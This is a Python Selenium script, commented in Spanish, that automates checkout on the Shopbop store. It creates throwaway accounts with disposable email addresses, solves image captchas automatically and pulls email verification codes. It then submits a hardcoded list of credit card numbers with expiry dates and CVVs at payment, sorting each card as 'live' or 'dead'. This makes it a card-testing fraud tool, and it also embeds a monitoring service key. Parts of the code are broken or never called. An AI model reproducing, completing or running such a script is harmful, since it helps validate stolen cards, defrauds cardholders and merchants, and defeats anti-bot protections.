import selenium
import random
import string
import time
from faker import Faker
from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver import ActionChains
from selenium.webdriver.support.select import Select
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
from random import seed
from random import randint
from time import sleep
import sentry_sdk
from captche import imagencaptche

sentry_sdk.init(
    "https://bed75d6213c14bbc8cf160276a94e04f@o503926.ingest.sentry.io/5589714",
    traces_sample_rate=1.0
)
import sys, json, time

global data
num=0
cont=0
correo=""
captche=""
opt=""
clave=""
correo=""
producto=""
fake = Faker(['en-US', 'en_US', 'en_US', 'en-US'])
first_name=print(fake.first_name())
last_name=print(fake.last_name())
city=print(fake.city())
street_address=print(fake.street_address())
state=print(fake.state())
zipcode=print(fake.zipcode())
phone_number=print(fake.phone_number())

def click_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).click()

def click_id(driver,elemet):
    driver.find_element_by_id(elemet).click()
    

def submit_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).submit()

def submit_id(driver,elemet):
    driver.find_element_by_id(elemet).submit()

def submit_name(driver,elemet):
    driver.find_element_by_name(elemet).submit()

def send_keys_xpath(driver,elemt,keys):
    driver.find_element_by_xpath(elemt).send_keys(keys)

def send_keys_id(driver,elemt,keys):
    driver.find_element_by_id(elemt).send_keys(keys)

def get_random_string(length):
    letters = string.ascii_lowercase
    result_str = ''.join(random.choice(letters) for i in range(length))
    return result_str

def randomnumber(inicio,fin):
    seed(1)
    for _ in range(fin):
        value = randint(inicio, fin)
        return value

def iselementpresent(driver,by):
    try:
        sleep(1)
        driver.find_element_by_xpath(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_id(driver,by):
    try:
        sleep(1)
        driver.find_element_by_id(by);
        return True
    except NoSuchElementException:
        return False

def elementdisplayed(driver,elemet):
    if driver.find_element_by_xpath(elemet).is_displayed():
        return True
    else:
        return False
    

def tiempoelemento(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def tiempoelemento_id(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent_id(driver,by):
                if driver.find_element_by_id(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def restart(driver):
     global cont
     cont=1
     driver.close()
     driver.quit()
     sleep(1)
     load()

def sum():
    global num
    global cont
    num+=1
    cont+=1

def getemail(driver):
    try:
        global correo
        driver.execute_script("window.open();")
        driver.switch_to.window(driver.window_handles[1])
        sleep(0.3)
        driver.get("https://www.abandonmail.com/es")
        sleep(3)
        if(tiempoelemento(driver,"//*[@id='randombtn']")):
            click_xpath(driver,"//*[@id='randombtn']")
            sleep(1)
        else:
            restart(driver)
        if(tiempoelemento(driver,"//*[@id='emailtouse']")):
            correo = driver.find_element_by_xpath("//*[@id='emailtouse']").get_attribute("value")
            sleep(1)
        else:
            restart(driver)
        sleep(3)
        driver.switch_to.window(driver.window_handles[0])
        return correo
    except Exception as ex:
        print(str(ex))
    


def datosusurio(driver):
    try:
        global captche
        global opt
        send_keys_id(driver,"ap_customer_name","DAVID REYES")
        sleep(0.8)
        send_keys_id(driver,"ap_email",correo)
        sleep(0.8)
        send_keys_id(driver,"ap_password","Ke"+clave)
        sleep(0.8)
        send_keys_id(driver,"ap_password_check","Ke"+clave)
        sleep(0.8)
        submit_id(driver,"continue")
        sleep(3)
        #captche
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[2]/div/img")):
            captche=imagencaptche(driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[2]/div/img").get_attribute("src"))
            sleep(0.5)
            send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div/form/div[2]/input",captche)
            sleep(1)
            submit_name(driver,"cvf_captcha_captcha_action")
            sleep(1)
        #puzzle
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div/div[1]/span")):
            texto=driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div/div[1]/span").text
            if(texto.strip()=="Resuelve este puzle para que sepamos que eres una persona real"):
                restart(driver)
        #codigo web
        if(iselementpresent(driver,"//*[@id='cvf-page-content']/div/div/div[1]/form/div[1]/div[1]/h1")):
            texto=driver.find_element_by_xpath("//*[@id='cvf-page-content']/div/div/div[1]/form/div[1]/div[1]/h1").text
            if(texto.strip()=="Verificar dirección de correo electrónico"):
                sleep(1)
                driver.switch_to.window(driver.window_handles[1])
                sleep(0.5)
                if(tiempoelemento(driver,"//*[@id='refresh']")):
                    click_xpath(driver,"//*[@id='refresh']")
                    sleep(1)
                    if(tiempoelemento(driver,"//*[@id='inbox']/table/tbody/tr")):
                        click_xpath(driver,"//*[@id='inbox']/table/tbody/tr")
                        sleep(1)
                        if(tiempoelemento(driver,"//*[@id='message-frame']")):
                            driver.switch_to.frame(driver.find_element_by_xpath("//*[@id='message-frame']"))
                            sleep(1)
                            if(iselementpresent(driver,"//*[@id='verificationMsg']/p[2]")):
                                opt=driver.find_element_by_xpath("//*[@id='verificationMsg']/p[2]").text
                                sleep(2)
                                driver.switch_to.window(driver.window_handles[0])
                                sleep(1)
                                driver.switch_to.parent_frame()
                                sleep(1)
                                send_keys_xpath(driver,"//*[@id='cvf-page-content']/div/div/div[1]/form/div[2]/input",opt)
                                submit_xpath(driver,"/html/body/div[1]/div[2]/div/div/div/div/div/div[1]/form/div[4]/span/span/input")
                                sleep(1)
                            else:
                                restart(driver)

                        else:
                            restart(driver)
                    else:
                        restart(driver)
                else:
                    restart(driver)
        if(tiempoelemento_id(driver,"select-birthday-month")):
            edad(driver)
        else:
            restart(driver)
    except Exception as ex:
        print(str(ex))
    

def edad(driver):
    print("")
    sleep(50)

def selectproducto(driver):
    sleep(2)
    if(iselementpresent(driver,"//*[@id='sizeList']/div")):
        click_xpath(driver,"//*[@id='sizeList']/div")
        sleep(1)
    if(iselementpresent(driver,"//*[@id='sizeList']/div[1]")):
        click_xpath(driver,"//*[@id='sizeList']/div[1]")
        sleep(1)

    if(tiempoelemento(driver,"/html[1]/body[1]/div[12]/div[1]/div[1]/div[1]/div[1]/div[1]/div[1]/div[3]/div[3]/button[1]/span[1]")):
        sleep(1)
        click_xpath(driver,"/html[1]/body[1]/div[12]/div[1]/div[1]/div[1]/div[1]/div[1]/div[1]/div[3]/div[3]/button[1]/span[1]")
    else:
        restart(driver)
    
    sleep(3)

    if(tiempoelemento(driver,"//button[@class='pdp-button  '][contains(.,'Checkout')]")):
        click_xpath(driver,"//button[@class='pdp-button  '][contains(.,'Checkout')]")
    else:
        restart(driver)
    sleep(2)
    if(tiempoelemento(driver,"//a[@id='checkoutButtonPrimary']")):
        click_xpath(driver,"//a[@id='checkoutButtonPrimary']")
        sleep(3)
    else:
        restart(driver)

    if(tiempoelemento_id(driver,"createAccountSubmit")):
        click_id(driver,"createAccountSubmit")
        sleep(2)
    else:
        restart(driver)

    getemail(driver)

    if(tiempoelemento_id(driver,"ap_customer_name")):
        datosusurio(driver)
    else:
        restart(driver)



def load():
    #print("inicio")
    global clave
    global producto
    options = webdriver.ChromeOptions()
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--blink-settings=imagesEnabled=false")
    options.add_argument("--incognito")
    #options.set_headless()
    driver = webdriver.Chrome(options=options)
    driver.get("https://www.shopbop.com/jewelry-accessories/br/v=1/13539.htm")
    sleep(1)
    #correo="joseffernandez3"+get_random_string(5)+"@gmail.com"
    clave=get_random_string(10)
      

    try:
        ##PAIS DIFERENTE A ESTDOS UNIDOS
        if iselementpresent_id(driver,"esw-no-thanks"):
            sleep(3)
            click_id(driver,"esw-no-thanks")
        
        if(tiempoelemento_id(driver,"siteContainer")):
            sleep(1)
            click_xpath(driver,"/html/body/div[12]/div[1]/div[2]/form/div/div[2]/div[1]")
            sleep(1.5)
            click_xpath(driver,"/html/body/div[12]/div[1]/div[2]/form/div/div[2]/div[2]/div/div[2]")
        else:
            restart(driver)

            
        
        sleep(0.3);
        producto = str(randomnumber(1, 20));
        print("producto "+producto)
        if(tiempoelemento(driver,"/html/body/div[12]/div[1]/div[2]/div[3]/ul/li[" + producto + "]/div/a")):
            click_xpath(driver,"/html/body/div[12]/div[1]/div[2]/div[3]/ul/li[" + producto + "]/div/a")
        else:
            restart(driver)

        if(tiempoelemento(driver,"//*[@id='sizeList']/div")):
            selectproducto(driver)
        else:
            restart(driver)
  
    except Exception as ex:
        #print(str(ex))
        restart(driver)

def test_func(x):
    return x + 1

def pagar(driver):
    try:
       #print("pagaaaar")
       if num<len(data):
           if cont<3:
               datos = data[num].split('|');
               cc=datos[0]
               mes=datos[1]
               anio=datos[2]
               ccv=datos[3]
               driver.switch_to.frame(driver.find_element_by_xpath("//*[@id='eProtect-iframe']"))
               sleep(0.8)
               send_keys_xpath(driver,"//*[@id='accountNumber']",cc)
               sleep(0.3)
               select = Select(driver.find_element_by_xpath("//*[@id='expMonth']"))
               select.select_by_value(mes)
               sleep(0.3)
               selectanio = Select(driver.find_element_by_xpath("//*[@id='expYear']"))
               selectanio.select_by_visible_text(anio)
               sleep(0.3)
               if len(ccv)==3:
                   send_keys_xpath(driver,"//*[@id='cvv']",'000')
               if len(ccv)==4:
                   send_keys_xpath(driver,"//*[@id='cvv']",'0000')
               sleep(0.3)
               driver.switch_to.parent_frame()
               sleep(1)
               click_xpath(driver,"//*[@id='checkout-payment-options']/div/div[4]/div[3]/div/form/div[4]/div[2]/button[2]")
               sleep(0.3)
               if tiempoelemento(driver,"//*[@id='checkout-commit-order']/div/div/form/div[2]/div[2]/button"):
                   submit_xpath(driver,"//*[@id='checkout-commit-order']/div/div/form/div[2]/div[2]/button")
                   sleep(0.3)
               else:
                   restart(driver)

               sleep(0.3)

               if confirmar(driver):
                   
                   print("live "+str(data[num]))
                   sum()
                   restart(driver);
               else:
                   
                   print("dead "+str(data[num]))
                   sum()
                   pagar(driver)
           else:
               restart(driver)
       else:
           sys.exit(1)

    except Exception as ex:
        print(str(ex))
        restart(driver)


def confirmar(driver):
    estado = "";
    resp = False;
    tiempo = 0;

    while estado=="":
        if tiempo<30:
            if iselementpresent(driver,"//*[@id='header-main-wrap']/div[3]/div/div/div/div"):
                if elementdisplayed(driver,"//*[@id='header-main-wrap']/div[3]/div/div/div/div"):
                    if driver.find_element_by_xpath("//*[@id='header-main-wrap']/div[3]/div/div/div/div").text != "" :
                        estado = "dead";
            if iselementpresent(driver,"//*[@id='skip-nav']/div/div/div/div[1]/div/div/p[1]"):
                if elementdisplayed(driver,"//*[@id='skip-nav']/div/div/div/div[1]/div/div/p[1]"):
                    if driver.find_element_by_xpath("//*[@id='skip-nav']/div/div/div/div[1]/div/div/p[1]").text != "" :
                        estado = "live";

            if iselementpresent(driver,"//*[@id='extole-js-panel-email']/form/div[1]/div[1]/div/ul/li[1]/span"):
                if elementdisplayed(driver,"//*[@id='extole-js-panel-email']/form/div[1]/div[1]/div/ul/li[1]/span"):
                    if driver.find_element_by_xpath("//*[@id='extole-js-panel-email']/form/div[1]/div[1]/div/ul/li[1]/span").text != "" :
                        estado = "live";
            
        else:
            estado = "error";
        tiempo=tiempo+1

    if estado=="dead":
        sleep(1)
        driver.execute_script("document.querySelector('#checkout-payment-options > div > div.section-review-header.row.row-tight > div.col-xs-5.section-review-change-wrapper > a').click();")
        sleep(2)
        return False

    if estado=="live":
        return True

    if estado=="error":
        restart(driver)
        return False



try:
    #data = (sys.argv[1])
    data="[ 4168328963301630|01|2024|283 , 5523140001001057|01|2024|644 , 5111380100767442|06|2022|502 ]"
   
except:
    print ('ERROR')
    sys.exit(1)
data= (data.replace("[",""))
data= (data.replace("]",""))
data= (data.replace(" ",""))

data=data.split(",");
# for a in range(0,len(data)):
#     print(data[a])

load()









